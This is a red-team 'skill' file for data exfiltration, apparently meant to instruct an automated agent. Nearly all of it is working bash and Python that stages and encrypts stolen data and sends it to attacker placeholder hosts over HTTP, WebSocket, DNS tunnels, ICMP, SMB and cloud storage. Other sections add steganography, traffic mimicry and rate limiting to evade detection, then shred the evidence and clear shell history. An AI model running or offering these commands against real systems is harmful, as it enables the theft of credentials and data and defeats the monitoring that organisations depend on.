---
name: exfiltration
description: >
  Data exfiltration skill for red team operations. Covers channel selection based on
  egress restrictions, HTTP/DNS/ICMP/SMB/cloud exfiltration, encryption, chunking,
  rate limiting, steganography, and data integrity verification.
metadata:
  type: skill
  tags:
    - exfiltration
    - data-theft
    - covert-channel
    - dns-tunnel
    - red-team
  mitre_attack:
    - T1048 - Exfiltration Over Alternative Protocol
    - T1048.001 - Exfiltration Over Symmetric Encrypted Non-C2 Protocol
    - T1048.002 - Exfiltration Over Asymmetric Encrypted Non-C2 Protocol
    - T1048.003 - Exfiltration Over Unencrypted Non-C2 Protocol
    - T1041 - Exfiltration Over C2 Channel
    - T1567 - Exfiltration Over Web Service
    - T1567.002 - Exfiltration to Cloud Storage
    - T1029 - Scheduled Transfer
    - T1030 - Data Transfer Size Limits
---

# Data Exfiltration

## Overview

After collecting target data (credentials, documents, database dumps, keys), the
worker must exfiltrate it through available channels while avoiding detection. The
channel choice depends on egress restrictions, monitoring capabilities, and data size.

## 1. Pre-Exfiltration: Data Staging

### Identify and Prepare Data

```bash
# Compress before exfiltration
tar czf /tmp/.data.tar.gz /path/to/target/data 2>/dev/null

# Encrypt the archive
openssl enc -aes-256-cbc -pbkdf2 -in /tmp/.data.tar.gz -out /tmp/.data.enc -pass pass:$(openssl rand -hex 16)

# Or with GPG
gpg --batch --yes --passphrase "$(openssl rand -hex 16)" --cipher-algo AES256 -c /tmp/.data.tar.gz

# Check file size for channel planning
ls -lh /tmp/.data.enc
SIZE=$(stat -c%s /tmp/.data.enc 2>/dev/null || stat -f%z /tmp/.data.enc 2>/dev/null)
echo "Data size: $SIZE bytes"
```

### Egress Testing

```bash
echo "=== Egress Channel Testing ==="

# HTTP/HTTPS
curl -s -o /dev/null -w "%{http_code}" https://ATTACKER_SERVER/test 2>/dev/null && echo "HTTP/S: OPEN"

# DNS
dig +short test.ATTACKER_DOMAIN @8.8.8.8 2>/dev/null && echo "DNS: OPEN"
nslookup test.ATTACKER_DOMAIN 2>/dev/null && echo "DNS (nslookup): OPEN"

# ICMP
ping -c 1 -W 2 ATTACKER_IP 2>/dev/null && echo "ICMP: OPEN"

# Common outbound ports
for port in 80 443 53 8080 8443 25 587 993 995; do
  (echo >/dev/tcp/ATTACKER_IP/$port) 2>/dev/null && echo "TCP/$port: OPEN"
done

# WebSocket
# Try upgrading HTTP to WebSocket connection

# Cloud services (often allowed even in restricted networks)
curl -s -o /dev/null -w "%{http_code}" https://s3.amazonaws.com 2>/dev/null && echo "AWS S3: REACHABLE"
curl -s -o /dev/null -w "%{http_code}" https://blob.core.windows.net 2>/dev/null && echo "Azure Blob: REACHABLE"
curl -s -o /dev/null -w "%{http_code}" https://storage.googleapis.com 2>/dev/null && echo "GCP Storage: REACHABLE"
```

## 2. HTTP/HTTPS Exfiltration

### Direct Upload

```bash
# Simple POST
curl -X POST -F "file=@/tmp/.data.enc" https://ATTACKER_SERVER/upload

# Base64 in POST body
base64 /tmp/.data.enc | curl -X POST -d @- https://ATTACKER_SERVER/receive

# Chunked upload (avoid large request detection)
split -b 100000 /tmp/.data.enc /tmp/.chunk_
for f in /tmp/.chunk_*; do
  CHUNK_NAME=$(basename $f)
  curl -s -X POST -F "chunk=$CHUNK_NAME" -F "data=@$f" https://ATTACKER_SERVER/upload
  sleep $(shuf -i 3-10 -n 1)  # Random delay between 3-10 seconds
  rm -f "$f"
done

# Using PUT method
curl -s -X PUT -T /tmp/.data.enc https://ATTACKER_SERVER/files/data.enc

# Through HTTPS with client cert (if available)
curl -s --cert /path/to/cert.pem --key /path/to/key.pem -X POST -F "file=@/tmp/.data.enc" https://ATTACKER_SERVER/upload
```

### Blending with Normal Traffic

```bash
# Disguise as normal API call
curl -s -X POST https://ATTACKER_SERVER/api/v1/health \
  -H "Content-Type: application/json" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
  -d "{\"status\":\"ok\",\"data\":\"$(base64 -w0 /tmp/.data.enc)\"}"

# Disguise as image upload
cp /tmp/.data.enc /tmp/.data.jpg
curl -s -X POST https://ATTACKER_SERVER/images/upload \
  -H "Content-Type: image/jpeg" \
  --data-binary @/tmp/.data.jpg

# Through legitimate services (Pastebin-like)
# Use transfer.sh
curl --upload-file /tmp/.data.enc https://transfer.sh/data.enc

# Use file.io (auto-deletes after first download)
curl -F "file=@/tmp/.data.enc" https://file.io
```

### WebSocket Exfiltration

```bash
python3 << 'WSEXFIL'
import asyncio, websockets, base64, os

async def exfiltrate():
    uri = "wss://ATTACKER_SERVER/ws"
    async with websockets.connect(uri) as ws:
        with open("/tmp/.data.enc", "rb") as f:
            while chunk := f.read(4096):
                await ws.send(base64.b64encode(chunk).decode())
                await asyncio.sleep(0.5)
        await ws.send("EOF")

asyncio.get_event_loop().run_until_complete(exfiltrate())
WSEXFIL
```

## 3. DNS Exfiltration

Best when only DNS is allowed outbound. Slower but very stealthy.

### Manual DNS Exfiltration

```bash
# Encode data as DNS queries (each label max 63 chars, total max 253)
# Base32 is safer for DNS labels than base64

# Small data: encode in subdomain labels
DATA=$(cat /tmp/creds.txt | base32 -w0 | tr '=' '-')
# Split into 60-char chunks and send as DNS queries
echo "$DATA" | fold -w 60 | nl -ba | while read NUM CHUNK; do
  dig +short ${NUM}.${CHUNK}.exfil.ATTACKER_DOMAIN @DNS_SERVER 2>/dev/null
  sleep $(shuf -i 1-5 -n 1)
done

# Larger files: chunked DNS exfiltration
python3 << 'DNSEXFIL'
import base64, subprocess, time, random, hashlib, os

DOMAIN = "exfil.ATTACKER_DOMAIN"
FILE = "/tmp/.data.enc"
CHUNK_SIZE = 60  # Max safe DNS label size

with open(FILE, "rb") as f:
    data = base64.b32encode(f.read()).decode().replace("=", "")

total_chunks = (len(data) // CHUNK_SIZE) + 1
file_id = hashlib.md5(open(FILE, "rb").read()[:1024]).hexdigest()[:8]

# Send metadata first
meta = f"META.{file_id}.{total_chunks}.{os.path.getsize(FILE)}.{DOMAIN}"
subprocess.run(["dig", "+short", meta], capture_output=True, timeout=5)
time.sleep(1)

# Send data chunks
for i in range(total_chunks):
    chunk = data[i * CHUNK_SIZE:(i + 1) * CHUNK_SIZE]
    if chunk:
        query = f"{i}.{chunk}.{file_id}.{DOMAIN}"
        subprocess.run(["dig", "+short", query], capture_output=True, timeout=5)
        time.sleep(random.uniform(0.5, 3.0))  # Random delay

# Send completion marker
subprocess.run(["dig", "+short", f"DONE.{file_id}.{total_chunks}.{DOMAIN}"], capture_output=True, timeout=5)
print(f"Exfiltrated {total_chunks} chunks via DNS")
DNSEXFIL
```

### dnscat2

```bash
# If dnscat2 client available
# Server (attacker): ruby dnscat2.rb ATTACKER_DOMAIN --no-cache
./dnscat --dns domain=ATTACKER_DOMAIN --secret=shared_secret

# In dnscat2 session:
# upload /tmp/.data.enc /tmp/data.enc
```

### iodine (IP-over-DNS Tunnel)

```bash
# Server (attacker): iodined -f -c -P password 10.0.0.1 tunnel.ATTACKER_DOMAIN
# Client (target):
iodine -f -P password tunnel.ATTACKER_DOMAIN
# This creates a tun interface — full TCP/UDP through DNS
# Then use the tunnel like any other network
scp -o "ProxyCommand nc -X 5 -x 127.0.0.1:1080 %h %p" /tmp/.data.enc attacker@10.0.0.2:/tmp/
```

## 4. ICMP Exfiltration

When only ICMP (ping) is allowed outbound.

```bash
# Using ping data payload
python3 << 'ICMPEXFIL'
import subprocess, base64, time

FILE = "/tmp/.data.enc"
ATTACKER = "ATTACKER_IP"
CHUNK_SIZE = 56  # Max ICMP data in standard ping

with open(FILE, "rb") as f:
    data = f.read()

b64data = base64.b64encode(data).decode()
chunks = [b64data[i:i+CHUNK_SIZE] for i in range(0, len(b64data), CHUNK_SIZE)]

for i, chunk in enumerate(chunks):
    # -p flag sets the hex payload pattern
    hex_payload = chunk.encode().hex()
    subprocess.run(
        ["ping", "-c", "1", "-s", str(len(chunk)), "-p", hex_payload[:32], ATTACKER],
        capture_output=True, timeout=5
    )
    time.sleep(0.5)

print(f"Sent {len(chunks)} ICMP packets")
ICMPEXFIL

# Using icmpsh (interactive ICMP shell with file transfer)
# Attacker: python icmpsh_m.py ATTACKER_IP TARGET_IP
# Target: icmpsh.exe -t ATTACKER_IP
```

## 5. SMB Exfiltration

When inside a Windows/AD network with SMB access.

```bash
# Copy to attacker's SMB share
smbclient //ATTACKER_IP/share -U anonymous -N -c "put /tmp/.data.enc data.enc"

# Using net use (Windows)
# net use Z: \\ATTACKER_IP\share /user:anonymous ""
# copy C:\data.enc Z:\data.enc
# net use Z: /delete

# Through existing file shares (blend with normal SMB traffic)
smbclient //FILESERVER/share -U domain\\user%pass -c "put /tmp/.data.enc hidden_folder/data.enc"

# Using impacket
smbclient.py domain/user:pass@FILESERVER -c "use ShareName; put /tmp/.data.enc data.enc"
```

## 6. Cloud Storage Exfiltration

Often allowed through firewalls because cloud services are legitimate.

```bash
# AWS S3 (using discovered or attacker-controlled credentials)
export AWS_ACCESS_KEY_ID="attacker_key"
export AWS_SECRET_ACCESS_KEY="attacker_secret"
aws s3 cp /tmp/.data.enc s3://attacker-bucket/exfil/data.enc

# Using pre-signed URL (no AWS CLI needed)
curl -X PUT -T /tmp/.data.enc "https://attacker-bucket.s3.amazonaws.com/data.enc?X-Amz-Algorithm=..."

# Azure Blob (SAS token)
curl -X PUT -T /tmp/.data.enc \
  -H "x-ms-blob-type: BlockBlob" \
  "https://attackerstorage.blob.core.windows.net/exfil/data.enc?SAS_TOKEN"

# GCP Storage
curl -X PUT -T /tmp/.data.enc \
  -H "Authorization: Bearer $GCP_TOKEN" \
  "https://storage.googleapis.com/upload/storage/v1/b/attacker-bucket/o?uploadType=media&name=data.enc"

# Google Drive (via API)
curl -X POST -L \
  -H "Authorization: Bearer $GDRIVE_TOKEN" \
  -F "metadata={name:'data.enc'};type=application/json;charset=UTF-8" \
  -F "file=@/tmp/.data.enc;type=application/octet-stream" \
  "https://www.googleapis.com/upload/drive/v3/files?uploadType=multipart"
```

## 7. Covert Channels

### Steganography

```bash
# Hide data in an image (requires steghide)
steghide embed -cf cover_image.jpg -ef /tmp/.data.enc -p password -f 2>/dev/null

# Using Python PIL
python3 << 'STEG'
from PIL import Image
import struct

img = Image.open("cover.png")
pixels = list(img.getdata())

with open("/tmp/.data.enc", "rb") as f:
    data = f.read()

# Encode data length first
length = struct.pack(">I", len(data))
all_data = length + data

# LSB encoding
new_pixels = list(pixels)
bit_index = 0
for byte in all_data:
    for bit in range(8):
        if bit_index < len(new_pixels) * 3:
            pixel = list(new_pixels[bit_index // 3])
            channel = bit_index % 3
            pixel[channel] = (pixel[channel] & 0xFE) | ((byte >> (7 - bit)) & 1)
            new_pixels[bit_index // 3] = tuple(pixel)
        bit_index += 1

img.putdata(new_pixels)
img.save("output.png")
print(f"Encoded {len(data)} bytes in image")
STEG

# Then exfiltrate the image (looks like normal image traffic)
curl -X POST -F "image=@output.png" https://ATTACKER_SERVER/images/upload
```

### DNS TXT Record Channel

```bash
# Store data in DNS TXT records (attacker controls DNS zone)
# Read back:
dig +short TXT instructions.ATTACKER_DOMAIN

# Write (via dynamic DNS update or API)
# Each TXT record holds up to 255 bytes
```

## 8. Rate Limiting and Stealth

### Traffic Shaping

```bash
# Calculate safe exfiltration rate
# Normal DNS: ~100 queries/min is reasonable
# Normal HTTP: depends on the site's normal traffic

# Rate-limited exfiltration function
rate_limited_exfil() {
  FILE=$1
  DELAY_MIN=$2
  DELAY_MAX=$3
  CHUNK_SIZE=$4

  split -b $CHUNK_SIZE "$FILE" /tmp/.xchunk_
  TOTAL=$(ls /tmp/.xchunk_* | wc -l)
  CURRENT=0

  for chunk in /tmp/.xchunk_*; do
    CURRENT=$((CURRENT + 1))
    echo "Sending chunk $CURRENT/$TOTAL"
    curl -s -X POST -F "data=@$chunk" -F "id=$CURRENT" -F "total=$TOTAL" \
      https://ATTACKER_SERVER/receive 2>/dev/null
    DELAY=$(shuf -i ${DELAY_MIN}-${DELAY_MAX} -n 1)
    sleep $DELAY
    rm -f "$chunk"
  done
}

# Example: 50KB chunks, 5-15 second delays
rate_limited_exfil /tmp/.data.enc 5 15 50000
```

### Time-Based Exfiltration

```bash
# Only exfiltrate during business hours (blends with normal traffic)
HOUR=$(date +%H)
if [ "$HOUR" -ge 8 ] && [ "$HOUR" -le 18 ]; then
  # Exfiltrate during business hours
  rate_limited_exfil /tmp/.data.enc 10 30 25000
else
  echo "Outside business hours — waiting"
  sleep 3600
fi
```

### Protocol Mimicry

```bash
# Make exfiltration look like normal web browsing
curl -s -X POST https://ATTACKER_SERVER/api/analytics \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36" \
  -H "Accept: application/json" \
  -H "Accept-Language: en-US,en;q=0.9" \
  -H "Referer: https://www.google.com/" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "{\"event\":\"pageview\",\"data\":\"$(base64 -w0 /tmp/chunk_001)\"}"
```

## 9. Verification

### Data Integrity

```bash
# Generate checksum before exfiltration
sha256sum /tmp/.data.enc > /tmp/.data.sha256
cat /tmp/.data.sha256

# Exfiltrate the checksum separately
curl -s -X POST -d "$(cat /tmp/.data.sha256)" https://ATTACKER_SERVER/checksum

# On attacker side: verify
# sha256sum received_data.enc
# Compare with received checksum
```

### Confirm Receipt

```bash
# Check if attacker server acknowledges receipt
RESPONSE=$(curl -s https://ATTACKER_SERVER/status/$(cat /tmp/.data.sha256 | awk '{print $1}'))
if echo "$RESPONSE" | grep -q "received"; then
  echo "[+] Data exfiltration confirmed"
  # Clean up local staging
  shred -zu /tmp/.data.enc /tmp/.data.tar.gz /tmp/.data.sha256 2>/dev/null
fi
```

## 10. Channel Selection Decision Tree

```
Need to exfiltrate data?
├── Size < 1KB (credentials, keys)?
│   └── DNS TXT queries (fastest for small data)
├── Size 1KB - 1MB?
│   ├── HTTPS outbound? → HTTP POST (chunked)
│   ├── Only DNS? → DNS exfil (slow but reliable)
│   ├── Only ICMP? → ICMP data payload
│   └── SMB available? → Copy to file share
├── Size 1MB - 100MB?
│   ├── HTTPS outbound? → Chunked HTTP with rate limiting
│   ├── Cloud reachable? → S3/Azure Blob/GCS upload
│   ├── DNS only? → iodine tunnel → SCP through tunnel
│   └── C2 channel? → Through C2 (if bandwidth allows)
├── Size > 100MB?
│   ├── Full tunnel available? → SCP/rsync through tunnel
│   ├── Cloud storage? → Multi-part upload
│   └── Limited bandwidth? → Compress + encrypt + scheduled transfer
└── High detection risk?
    ├── Use steganography
    ├── Use protocol mimicry
    ├── Rate limit aggressively
    └── Only during business hours
```

## 11. Cleanup After Exfiltration

```bash
# Securely delete staged files
shred -vfzu /tmp/.data.* 2>/dev/null
shred -vfzu /tmp/.chunk_* 2>/dev/null
shred -vfzu /tmp/.xchunk_* 2>/dev/null

# Clear command history
history -d $(history | tail -n 20 | head -n 1 | awk '{print $1}')
# Or clear entirely
history -c && history -w

# Remove tool artifacts
rm -rf /tmp/chisel /tmp/dnscat* /tmp/iodine* 2>/dev/null
```
